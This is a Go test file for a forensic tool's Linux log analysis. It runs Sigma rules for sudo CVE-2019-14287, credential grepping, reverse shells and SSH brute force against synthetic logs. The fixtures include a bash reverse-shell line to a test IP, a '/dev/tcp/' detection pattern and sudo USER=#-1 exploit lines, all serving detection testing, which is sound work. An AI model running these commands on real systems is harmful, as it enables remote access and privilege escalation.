package analysis

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/hbriffaux/dfir-orc/backend/internal/sigma"
)

// Rules shaped like SigmaHQ's: a sudo field rule (CVE-2019-14287), an
// auditd rule using '|all' keywords and a generic keyword rule (any Linux
// log, shell histories included), plus a Windows rule that must be ignored.
const linuxTestRules = `
title: Sudo Privilege Escalation CVE-2019-14287
id: f74107df-b6c6-4e80-bf00-4170b658162b
status: test
logsource: {product: linux, service: sudo}
detection:
  selection_user:
    USER: ['#-*', '#*4294967295']
  condition: selection_user
level: high
---
title: Find credentials in files
id: df3fcaea-2715-4214-99c5-0056ea59eb35
status: test
logsource: {product: linux, service: auditd}
detection:
  selection:
    type: 'EXECVE'
  keywords:
    '|all':
      - 'grep'
      - 'password'
  condition: selection and keywords
level: high
---
title: Suspicious reverse shell command
id: 738d9bcf-6999-4fdb-b4ac-3033037db8ab
status: test
logsource: {product: linux}
detection:
  keywords:
    - '/dev/tcp/'
  condition: keywords
level: high
---
title: Windows only
id: 00000000-0000-0000-0000-000000000001
status: test
logsource: {product: windows, category: process_creation}
detection:
  selection:
    Image|endswith: '\cmd.exe'
  condition: selection
level: high
`

type recEvents struct {
	n        int
	untimed  int
	messages []string
}

func (m *recEvents) add(ts *time.Time, _ string, msg string, _ []byte) error {
	m.n++
	if ts == nil {
		m.untimed++
	}
	m.messages = append(m.messages, msg)
	return nil
}
func (m *recEvents) full() bool { return false }

func TestLinuxLogsEngine(t *testing.T) {
	root := t.TempDir()
	writeLog(t, root, "uploads/auto/etc/timezone", "Europe/Paris\n")

	var auth []string
	for i := 0; i < 25; i++ { // brute force: 25 failures in 4 minutes
		auth = append(auth, fmt.Sprintf("Nov 20 03:%02d:%02d web1 sshd[%d]: Failed password for invalid user u%d from 203.0.113.9 port %d ssh2",
			10+i/6, (i*10)%60, 100+i, i, 40000+i))
	}
	auth = append(auth,
		"Nov 20 03:20:00 web1 sshd[200]: Accepted password for root from 203.0.113.9 port 41000 ssh2",
		"Nov 20 03:21:00 web1 sudo:     www : TTY=pts/1 ; PWD=/tmp ; USER=#-1 ; COMMAND=/bin/bash",
		"Nov 20 03:22:00 web1 sshd[201]: Failed password for alice from 198.51.100.1 port 1 ssh2",
	)
	writeLog(t, root, "uploads/auto/var/log/auth.log", strings.Join(auth, "\n")+"\n")
	writeLog(t, root, "uploads/auto/var/log/audit/audit.log", strings.Join([]string{
		`type=SYSCALL msg=audit(1763606520.100:50): arch=c000003e syscall=59 success=yes exit=0 a0=55 a1=56 comm="grep" exe="/usr/bin/grep"`,
		`type=EXECVE msg=audit(1763606520.100:50): argc=4 a0="grep" a1="-r" a2="password" a3=2F7661722F7777772F68746D6C`,
		`type=PATH msg=audit(1763606520.100:50): item=0 name="/usr/bin/grep" nametype=NORMAL`,
		`type=EXECVE msg=audit(1763606530.000:51): argc=2 a0="ls" a1="-la"`,
	}, "\n")+"\n")
	writeLog(t, root, "uploads/auto/home/www/.bash_history", "id\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n")
	writeLog(t, root, "uploads/auto/var/log/httpd/access_log", "web log, not ours\n")

	rulesDir := filepath.Join(t.TempDir(), "sigma")
	if err := os.MkdirAll(rulesDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(rulesDir, "linux.yml"), []byte(linuxTestRules), 0o644); err != nil {
		t.Fatal(err)
	}
	rules, err := loadLinuxRulesFrom(dirSources(rulesDir))
	if err != nil {
		t.Fatal(err)
	}
	// 3 upstream + 3 platform detection rules (failure base, root login,
	// ambiguous sudo line) + 1 correlation.
	if rules.loaded() != 7 || len(rules.correlations) != 1 {
		t.Fatalf("loaded=%d correlations=%d unsupported=%v", rules.loaded(), len(rules.correlations), rules.unsupported)
	}

	ev, fd := &recEvents{}, &memFindings{}
	var log strings.Builder
	stats, skip, err := runLinuxLogsWith(context.Background(), func() (*linuxRuleSet, error) { return rules, nil }, root, "web1", ev, fd, &log)
	if err != nil || skip != "" {
		t.Fatalf("err=%v skip=%q\n%s", err, skip, log.String())
	}

	byTitle := map[string][]Finding{}
	for _, f := range fd.items {
		byTitle[f.RuleTitle] = append(byTitle[f.RuleTitle], f)
	}
	for title, n := range map[string]int{
		"Sudo Privilege Escalation CVE-2019-14287":           1,
		"Find credentials in files":                          1,
		"Suspicious reverse shell command":                   1,
		"Force brute SSH depuis une même adresse":            1,
		"Connexion SSH réussie en root":                      1,
		"Échec d'authentification SSH (base de corrélation)": 0, // suppressed, only feeds the correlation
	} {
		if len(byTitle[title]) != n {
			t.Errorf("%s: %d findings, want %d\n%s", title, len(byTitle[title]), n, log.String())
		}
	}
	bf := byTitle["Force brute SSH depuis une même adresse"]
	if len(bf) == 1 && !strings.Contains(bf[0].Target, "source_ip=203.0.113.9") {
		t.Errorf("brute force target: %s", bf[0].Target)
	}
	// Syslog local time (Europe/Paris, +01:00 in November) is stored in UTC.
	sudo := byTitle["Sudo Privilege Escalation CVE-2019-14287"]
	if len(sudo) == 1 && (sudo[0].TS == nil || sudo[0].TS.Hour() != 2 || sudo[0].TS.Minute() != 21) {
		t.Errorf("sudo ts %v", sudo[0].TS)
	}
	// Timeline: 28 auth lines, the 2 EXECVE records (SYSCALL and PATH are
	// evaluated but not copied) and 2 history lines without timestamp.
	if ev.n != 28+2+2 || ev.untimed != 2 {
		t.Errorf("timeline events=%d untimed=%d, messages=%v", ev.n, ev.untimed, ev.messages)
	}
	if stats["audit_not_copied"] != 2 || stats["files"] != 3 {
		t.Errorf("stats %+v", stats)
	}
	found := false
	for _, m := range ev.messages {
		if m == "EXECVE: grep -r password /var/www/html" {
			found = true
		}
	}
	if !found {
		t.Errorf("decoded EXECVE message missing: %v", ev.messages)
	}
}

// More failed logins than the memory kept for correlations holds: the brute
// force cannot be counted, and a finding says the correlation is incomplete
// instead of leaving the gap in a log.
func TestLinuxLogsCorrelationBudget(t *testing.T) {
	budget := correlationBudget
	defer func() { correlationBudget = budget }()
	correlationBudget = 2 << 10 // room for half a dozen events

	root := t.TempDir()
	var auth []string
	for i := 0; i < 25; i++ {
		auth = append(auth, fmt.Sprintf("2026-11-20T03:10:%02d+00:00 web1 sshd[%d]: Failed password for root from 203.0.113.9 port %d ssh2", i, 100+i, 40000+i))
	}
	auth = append(auth, "2026-11-20T03:11:00+00:00 web1 sudo:  mallory : TTY=pts/1 ; PWD=/tmp/x ; USER=nobody ; COMMAND=/bin/true ; USER=root ; COMMAND=/bin/sh")
	writeLog(t, root, "var/log/auth.log", strings.Join(auth, "\n")+"\n")
	rules, err := loadLinuxRulesFrom(nil)
	if err != nil {
		t.Fatal(err)
	}
	ev, fd := &recEvents{}, &memFindings{}
	var log strings.Builder
	stats, skip, err := runLinuxLogsWith(context.Background(), func() (*linuxRuleSet, error) { return rules, nil }, root, "web1", ev, fd, &log)
	if err != nil || skip != "" {
		t.Fatalf("err=%v skip=%q\n%s", err, skip, log.String())
	}
	byTitle := map[string][]Finding{}
	for _, f := range fd.items {
		byTitle[f.RuleTitle] = append(byTitle[f.RuleTitle], f)
	}
	gap := byTitle["Corrélation incomplète : Échec d'authentification SSH (base de corrélation)"]
	if len(gap) != 1 || len(byTitle["Force brute SSH depuis une même adresse"]) != 0 {
		t.Fatalf("détections : %v\n%s", byTitle, log.String())
	}
	dropped, _ := stats["correlation_capped"].(int)
	if dropped == 0 || dropped >= 25 || gap[0].Target != fmt.Sprintf("%d événements non comptés", dropped) || gap[0].Severity != "medium" {
		t.Errorf("non comptés : %d, cible %q", dropped, gap[0].Target)
	}
	// The line sudo wrote can be read two ways: reported by the platform rule.
	if amb := byTitle["Ligne sudo ambiguë (champ répété ou ligne coupée)"]; len(amb) != 1 || !strings.Contains(string(amb[0].Data), `"sudo_ambiguous":"true"`) {
		t.Errorf("ligne sudo ambiguë : %v", amb)
	}
}

// What is kept of an event is what a correlation reads, and each base rule
// has its own share of the memory.
func TestHitStore(t *testing.T) {
	rules, err := loadLinuxRulesFrom(nil)
	if err != nil {
		t.Fatal(err)
	}
	var base, other *sigma.Rule
	for r := range rules.correlated {
		base = r
	}
	for _, r := range rules.rules {
		if r != base {
			other = r
		}
	}
	s := newHitStore(rules.correlations, 2)
	if len(s.keys) != 1 || s.keys[0] != "source_ip" {
		t.Fatalf("champs gardés : %v", s.keys)
	}
	s.quota = 3*(hitOverhead+16+40) + internCost + len("203.0.113.9") // three events and the address they share
	at := time.Date(2026, 11, 20, 3, 0, 0, 0, time.UTC)
	ev := linuxEvent{fields: map[string]string{"source_ip": "203.0.113.9", "user": "root", "message": "x"}, search: strings.Repeat("a", 40)}
	for i := 0; i < 5; i++ {
		s.add(base, at, ev)
	}
	// A rule that floods does not take the room of another.
	s.add(other, at, ev)
	if len(s.hits) != 4 || s.dropped[base] != 2 || s.dropped[other] != 0 {
		t.Fatalf("%d gardés, %v non comptés", len(s.hits), s.dropped)
	}
	h := s.hits[0].Event
	if v, ok := h.Field("Source_IP"); v != "203.0.113.9" || !ok {
		t.Errorf("source_ip : %q", v)
	}
	if _, ok := h.Field("user"); ok || h.Raw() != ev.search {
		t.Errorf("événement réduit : %+v", h)
	}

	// A line of a megabyte with an address of a megabyte: what is kept is
	// short, charged to the rule, and distinct from another long address.
	s = newHitStore(rules.correlations, 1)
	long := strings.Repeat("9", 1<<20)
	s.add(base, at, linuxEvent{fields: map[string]string{"source_ip": long + "a"}, search: long})
	s.add(base, at, linuxEvent{fields: map[string]string{"source_ip": long + "b"}, search: long})
	a, _ := s.hits[0].Event.Field("source_ip")
	b, _ := s.hits[1].Event.Field("source_ip")
	if len(s.hits[0].Event.Raw()) > hitRawChars+4 || len(a) > hitValueChars+20 || a == b {
		t.Errorf("valeurs gardées : %d et %d caractères, distinctes : %v", len(s.hits[0].Event.Raw()), len(a), a != b)
	}
	if s.used[base] < 2*(hitOverhead+hitRawChars+hitValueChars) || s.used[base] > 4<<10 {
		t.Errorf("coût compté : %d", s.used[base])
	}
}

func TestLinuxLogsSkipsWithoutLogs(t *testing.T) {
	root := t.TempDir()
	writeLog(t, root, "Windows/System32/winevt/Logs/Security.evtx", "x")
	_, skip, err := runLinuxLogs(context.Background(), nil, nil, root, "h", &recEvents{}, &memFindings{}, &strings.Builder{})
	if err != nil || skip == "" {
		t.Fatalf("err=%v skip=%q", err, skip)
	}
}
